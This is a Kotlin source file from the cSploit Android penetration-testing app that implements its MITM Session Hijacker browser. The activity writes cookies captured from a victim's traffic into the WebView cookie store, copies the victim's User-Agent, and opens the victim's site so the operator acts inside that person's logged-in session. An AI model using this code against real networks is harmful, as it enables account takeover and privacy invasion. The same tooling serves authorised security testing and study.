/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm.hijacker

import android.annotation.TargetApi
import android.os.Build
import android.os.Bundle
import android.util.Patterns
import android.view.ViewGroup
import android.webkit.CookieManager
import android.webkit.CookieSyncManager
import android.webkit.WebChromeClient
import android.webkit.WebResourceRequest
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.activity.OnBackPressedCallback
import androidx.activity.compose.setContent
import androidx.appcompat.app.AppCompatActivity
import androidx.compose.foundation.Image
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.text.KeyboardActions
import androidx.compose.foundation.text.KeyboardOptions
import androidx.compose.material3.Button
import androidx.compose.material3.DropdownMenu
import androidx.compose.material3.DropdownMenuItem
import androidx.compose.material3.LinearProgressIndicator
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.platform.LocalSoftwareKeyboardController
import androidx.compose.ui.res.painterResource
import androidx.compose.ui.res.stringResource
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.input.ImeAction
import androidx.compose.ui.text.input.KeyboardType
import androidx.compose.ui.text.style.TextOverflow
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.compose.ui.viewinterop.AndroidView
import org.csploit.android.ui.compose.CSploitBrandHeader
import org.csploit.android.ui.compose.CSploitTheme
import org.csploit.android.R
import org.csploit.android.core.System
import java.util.Locale

/**
 * Navegador de la sesion secuestrada.
 *
 * Toda la interfaz es Compose: cabecera de marca
 * ([CSploitBrandHeader] + volver), titulo, botones visibles
 * atras/adelante/recargar, menu desplegable Compose, barra de
 * URL y progreso. Sin ActionBar, sin menu XML
 * (`R.menu.browser`) y sin subtitulo de ActionBar.
 *
 * Lo unico que no es Compose es el motor web, alojado en
 * `AndroidView`, y es imprescindible, no un atajo: no existe
 * motor web Compose y la inyeccion de cookies de la sesion
 * depende de que el [WebView] comparta el almacen de
 * [CookieManager] donde se escriben las cookies secuestradas
 * (ademas del User-Agent de la sesion). Una Custom Tab corre
 * en el perfil del navegador, no comparte ese almacen y
 * romperia la sesion inyectada, asi que no es alternativa.
 */
open class HijackerWebView : AppCompatActivity() {

    private var mSettings: WebSettings? = null
    private var mWebView: WebView? = null
    private var urlText by mutableStateOf("")
    private var progressValue by mutableIntStateOf(0)
    private var progressVisible by mutableStateOf(false)
    private var canGoBackState by mutableStateOf(false)
    private var canGoForwardState by mutableStateOf(false)

    /** Refleja en Compose el historial real del motor web. */
    private fun updateNavState() {
        canGoBackState = mWebView?.canGoBack() == true
        canGoForwardState = mWebView?.canGoForward() == true
    }

    private fun goBack() {
        if (mWebView?.canGoBack() == true)
            mWebView!!.goBack()
        updateNavState()
    }

    private fun goForward() {
        if (mWebView?.canGoForward() == true)
            mWebView!!.goForward()
        updateNavState()
    }

    private fun reload() {
        mWebView?.reload()
    }

    private fun stopLoading() {
        mWebView?.stopLoading()
        progressVisible = false
        updateNavState()
    }

    /** Volver de la cabecera: salir (no es el atras del historial). */
    private fun closeActivity() {
        mWebView?.stopLoading()
        finish()
        overridePendingTransition(R.anim.fadeout, R.anim.fadein)
    }

    /** Carga manual desde la barra de URL: solo http/https. */
    private fun loadManualUrl(raw: String?) {
        if (raw == null || mWebView == null)
            return
        var url = raw.trim()
        if (url.isEmpty() || url.indexOf(' ') >= 0)
            return
        if (!isHttpUrl(url)) {
            // Sin esquema se asume http; cualquier otro esquema
            // (file:, javascript:, data:, intent:, content:...) se rechaza.
            if (url.contains("://") || url.matches(Regex("(?i)^[a-z][a-z0-9+.-]*:.*")))
                return
            url = "http://" + url
        }
        val host = url.substring(url.indexOf("://") + 3)
        var cut = host.length
        for (c in charArrayOf('/', '?', '#', ':')) {
            val i = host.indexOf(c)
            if (i >= 0 && i < cut)
                cut = i
        }
        if (!isValidDomain(host.substring(0, cut)))
            return
        mWebView!!.loadUrl(url)
    }

    /** Borra todas las cookies (antes de inyectar sesion y al destruir). */
    private fun clearCookies() {
        try {
            val cm = CookieManager.getInstance()
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                cm.removeAllCookies(null)
                cm.flush()
            } else {
                CookieSyncManager.createInstance(this)
                cm.removeAllCookie()
                CookieSyncManager.getInstance().sync()
            }
        } catch (ignored: Exception) {
            // limpiar cookies nunca debe tumbar la actividad
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        val themePrefs = getSharedPreferences("THEME", 0)
        val isDark: Boolean = themePrefs.getBoolean("isDark", true)
        if (isDark)
            setTheme(R.style.DarkTheme)
        else
            setTheme(R.style.AppTheme)
        super.onCreate(savedInstanceState)
        // La cabecera es Compose; el tema claro aun trae
        // ActionBar y hay que ocultarla explicitamente.
        supportActionBar?.hide()
        val screenTitle =
            System.getCurrentTarget().toString() + " > MITM > Session Hijacker"
        setTitle(screenTitle)

        // Atras del sistema: primero historial web, si no salir.
        onBackPressedDispatcher.addCallback(
            this,
            object : OnBackPressedCallback(true) {
                override fun handleOnBackPressed() {
                    if (mWebView?.canGoBack() == true)
                        goBack()
                    else
                        closeActivity()
                }
            }
        )

        // Motor web creado en codigo y alojado en AndroidView
        // (imprescindible, ver cabecera de la clase).
        val webView = WebView(this)
        webView.setScrollBarStyle(android.view.View.SCROLLBARS_INSIDE_OVERLAY)
        // El tema no define scrollbarThumbVertical: sin drawable
        // propio, Android revienta al dibujar la barra
        // (ScrollBarDrawable.mutate() sobre null, cierre real
        // 2026-12-17 en la Terminal clasica). Se asigna thumb y
        // track verdes; en API < 29 se desactiva la barra.
        if (Build.VERSION.SDK_INT >= 29) {
            val thumb = android.graphics.drawable.GradientDrawable()
            thumb.setColor(0xFF39FF6A.toInt())
            thumb.cornerRadius = 8f
            val track = android.graphics.drawable.GradientDrawable()
            track.setColor(0x33000000)
            track.cornerRadius = 8f
            webView.verticalScrollbarThumbDrawable = thumb
            webView.verticalScrollbarTrackDrawable = track
            webView.horizontalScrollbarThumbDrawable = thumb
            webView.horizontalScrollbarTrackDrawable = track
        } else {
            webView.isVerticalScrollBarEnabled = false
            webView.isHorizontalScrollBarEnabled = false
        }
        mWebView = webView
        mSettings = webView.getSettings()

        mSettings!!.setJavaScriptEnabled(true)
        mSettings!!.setJavaScriptCanOpenWindowsAutomatically(false)
        mSettings!!.setAllowFileAccess(false)
        mSettings!!.setAllowContentAccess(false)
        mSettings!!.setAllowFileAccessFromFileURLs(false)
        mSettings!!.setAllowUniversalAccessFromFileURLs(false)
        mSettings!!.setBuiltInZoomControls(true)
        mSettings!!.setUserAgentString(DEFAULT_USER_AGENT)
        mSettings!!.setUseWideViewPort(true)

        setContent {
            CSploitTheme(dark = isDark) {
                var menuExpanded by remember { mutableStateOf(false) }
                val keyboard = LocalSoftwareKeyboardController.current
                Surface(
                    modifier = Modifier.fillMaxSize(),
                    color = MaterialTheme.colorScheme.background
                ) {
                    Column(modifier = Modifier.fillMaxSize()) {
                        Column(
                            modifier = Modifier
                                .fillMaxWidth()
                                .padding(
                                    start = 16.dp,
                                    top = 14.dp,
                                    end = 16.dp
                                )
                        ) {
                            CSploitBrandHeader()
                            Spacer(Modifier.height(10.dp))
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Image(
                                    painter = painterResource(R.drawable.ic_hex_back),
                                    contentDescription =
                                        stringResource(R.string.ui_close),
                                    modifier = Modifier
                                        .size(40.dp)
                                        .padding(2.dp)
                                        .clickable(onClick = ::closeActivity)
                                )
                                Spacer(Modifier.width(12.dp))
                                Text(
                                    text = screenTitle,
                                    color = MaterialTheme.colorScheme.onSurface,
                                    fontSize = 18.sp,
                                    fontWeight = FontWeight.Bold,
                                    maxLines = 2,
                                    overflow = TextOverflow.Ellipsis,
                                    modifier = Modifier.weight(1f)
                                )
                                Box {
                                    Image(
                                        painter =
                                            painterResource(R.drawable.ic_hex_more),
                                        contentDescription = "Menu",
                                        modifier = Modifier
                                            .size(40.dp)
                                            .padding(2.dp)
                                            .clickable { menuExpanded = true }
                                    )
                                    DropdownMenu(
                                        expanded = menuExpanded,
                                        onDismissRequest = { menuExpanded = false }
                                    ) {
                                        DropdownMenuItem(
                                            text = { Text("Back") },
                                            enabled = canGoBackState,
                                            onClick = {
                                                menuExpanded = false
                                                goBack()
                                            }
                                        )
                                        DropdownMenuItem(
                                            text = { Text("Forward") },
                                            enabled = canGoForwardState,
                                            onClick = {
                                                menuExpanded = false
                                                goForward()
                                            }
                                        )
                                        DropdownMenuItem(
                                            text = { Text("Reload") },
                                            onClick = {
                                                menuExpanded = false
                                                reload()
                                            }
                                        )
                                        DropdownMenuItem(
                                            text = {
                                                Text(stringResource(R.string.stop))
                                            },
                                            enabled = progressVisible,
                                            onClick = {
                                                menuExpanded = false
                                                stopLoading()
                                            }
                                        )
                                    }
                                }
                            }
                            Spacer(Modifier.height(10.dp))
                            Row(
                                modifier = Modifier.fillMaxWidth(),
                                horizontalArrangement = Arrangement.spacedBy(8.dp)
                            ) {
                                Button(
                                    onClick = ::goBack,
                                    enabled = canGoBackState,
                                    modifier = Modifier.weight(1f)
                                ) {
                                    Image(
                                        painter =
                                            painterResource(R.drawable.ic_hex_back),
                                        contentDescription = null,
                                        modifier = Modifier.size(20.dp)
                                    )
                                    Spacer(Modifier.width(4.dp))
                                    Text("Back")
                                }
                                Button(
                                    onClick = ::goForward,
                                    enabled = canGoForwardState,
                                    modifier = Modifier.weight(1f)
                                ) {
                                    Image(
                                        painter = painterResource(
                                            R.drawable.ic_hex_forward
                                        ),
                                        contentDescription = null,
                                        modifier = Modifier.size(20.dp)
                                    )
                                    Spacer(Modifier.width(4.dp))
                                    Text("Forward")
                                }
                                Button(
                                    onClick = ::reload,
                                    modifier = Modifier.weight(1f)
                                ) {
                                    Image(
                                        painter = painterResource(
                                            R.drawable.ic_hex_refresh
                                        ),
                                        contentDescription = null,
                                        modifier = Modifier.size(20.dp)
                                    )
                                    Spacer(Modifier.width(4.dp))
                                    Text("Reload")
                                }
                            }
                            Spacer(Modifier.height(8.dp))
                            OutlinedTextField(
                                value = urlText,
                                onValueChange = { urlText = it },
                                singleLine = true,
                                label = { Text("URL") },
                                keyboardOptions = KeyboardOptions(
                                    keyboardType = KeyboardType.Uri,
                                    imeAction = ImeAction.Done
                                ),
                                keyboardActions = KeyboardActions(
                                    onDone = {
                                        loadManualUrl(urlText)
                                        keyboard?.hide()
                                        mWebView?.requestFocus()
                                    }
                                ),
                                modifier = Modifier.fillMaxWidth()
                            )
                            Spacer(Modifier.height(8.dp))
                        }
                        if (progressVisible)
                            LinearProgressIndicator(
                                progress = { progressValue / 100f },
                                modifier = Modifier.fillMaxWidth()
                            )
                        // Solo el motor: renderiza la pagina con la
                        // sesion inyectada; sin UI propia de navegador.
                        AndroidView(
                            factory = { webView },
                            modifier = Modifier
                                .weight(1f)
                                .fillMaxWidth()
                        )
                    }
                }
            }
        }

        mWebView!!.setWebViewClient(object : WebViewClient() {
            @Deprecated("Deprecated in Java")
            override fun shouldOverrideUrlLoading(view: WebView?, url: String?): Boolean {
                if (isHttpUrl(url)) {
                    view!!.loadUrl(url!!)
                    urlText = url
                }
                return true
            }

            @TargetApi(Build.VERSION_CODES.LOLLIPOP)
            override fun shouldOverrideUrlLoading(
                view: WebView?,
                request: WebResourceRequest?
            ): Boolean {
                val url = if (request != null && request.getUrl() != null)
                    request.getUrl().toString() else null
                if (isHttpUrl(url)) {
                    view!!.loadUrl(url!!)
                    urlText = url
                }
                return true
            }

            override fun doUpdateVisitedHistory(
                view: WebView?,
                url: String?,
                isReload: Boolean
            ) {
                super.doUpdateVisitedHistory(view, url, isReload)
                if (!url.isNullOrEmpty())
                    urlText = url
                updateNavState()
            }

            override fun onPageFinished(view: WebView?, url: String?) {
                super.onPageFinished(view, url)
                if (!url.isNullOrEmpty())
                    urlText = url
                updateNavState()
            }
        })

        mWebView!!.setWebChromeClient(object : WebChromeClient() {

            override fun onProgressChanged(view: WebView?, progressValue: Int) {
                // Antes esto escribia el subtitulo de la ActionBar y
                // pisaba la barra de URL en cada avance; ahora solo
                // alimenta el progreso Compose y el estado de botones.
                progressVisible = progressValue in 1..99
                this@HijackerWebView.progressValue = progressValue
                updateNavState()
            }
        })

        // Limpiar cualquier sesion anterior antes de inyectar la nueva.
        clearCookies()

        val session = System.getCustomData() as Session?
        if (session != null) {
            var domain: String? = null
            var rawcookie: String? = null

            for (cookie in session.mCookies!!.values) {
                val cookieDomain = normalizeDomain(cookie.getDomain())
                val name = cookie.getName()
                val value = cookie.getValue()
                // Dominio validado y sin inyeccion de atributos via nombre/valor.
                if (cookieDomain == null || name == null || value == null
                    || name.contains(";") || name.contains("=") || name.contains(" ")
                    || value.contains(";") || value.contains("\r") || value.contains("\n")
                )
                    continue
                domain = cookieDomain
                rawcookie = name + "=" + value +
                    "; domain=" + domain + "; path=/" +
                    (if (session.mHTTPS) ";secure" else "")

                CookieManager.getInstance().setCookie(
                    (if (session.mHTTPS) "https" else "http") + "://" + domain, rawcookie
                )
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                val cm = CookieManager.getInstance()
                cm.flush()
            } else {
                CookieSyncManager.getInstance().startSync()
            }

            if (session.mUserAgent != null
                && session.mUserAgent!!.isEmpty() == false
            )
                mSettings!!.setUserAgentString(session.mUserAgent)

            if (domain != null && isValidDomain(domain)) {
                var url = (if (session.mHTTPS) "https" else "http") + "://"

                if (!Patterns.IP_ADDRESS.matcher(domain).matches()
                    && !domain.startsWith("www.")
                )
                    url += "www."

                url += domain

                if (isHttpUrl(url)) {
                    mWebView!!.loadUrl(url)
                    mWebView!!.requestFocus()
                }
            }
        }
        updateNavState()
    }

    override fun onDestroy() {
        // No dejar la sesion inyectada en el CookieManager global.
        clearCookies()
        if (mWebView != null) {
            mWebView!!.stopLoading()
            (mWebView!!.parent as? ViewGroup)?.removeView(mWebView)
            mWebView!!.destroy()
            mWebView = null
            mSettings = null
        }
        clearCookies()
        super.onDestroy()
    }

    override fun onResume() {
        super.onResume()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val cm = CookieManager.getInstance()
            cm.flush()
        } else {
            CookieSyncManager.getInstance().startSync()
        }
    }

    override fun onPause() {
        super.onPause()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val cm = CookieManager.getInstance()
            cm.flush()
        } else {
            CookieSyncManager.getInstance().startSync()
        }
    }

    companion object {
        private const val DEFAULT_USER_AGENT: String =
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_7_5) AppleWebKit/537.4 (KHTML, like Gecko) Chrome/22.0.1229.94 Safari/537.4"

        /** Solo se permite navegar a http/https. */
        private fun isHttpUrl(url: String?): Boolean {
            if (url == null)
                return false
            val lower = url.trim().lowercase(Locale.US)
            return (lower.startsWith("http://") || lower.startsWith("https://"))
                && lower.indexOf(' ') < 0
        }

        /** Hostname o IPv4 valido, sin /, ?, @, espacios ni puerto. */
        private fun isValidDomain(domain: String?): Boolean {
            if (domain == null)
                return false
            val d = if (domain.startsWith(".")) domain.substring(1) else domain
            if (d.isEmpty() || d.length > 253)
                return false
            if (Patterns.IP_ADDRESS.matcher(d).matches())
                return true
            return d.matches(
                Regex("(?i)[a-z0-9]([a-z0-9-]*[a-z0-9])?(\\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)+")
            )
        }

        private fun normalizeDomain(domain: String?): String? {
            if (domain == null)
                return null
            var d = domain.trim().lowercase(Locale.US)
            if (d.startsWith("."))
                d = d.substring(1)
            return if (isValidDomain(d)) d else null
        }
    }
}
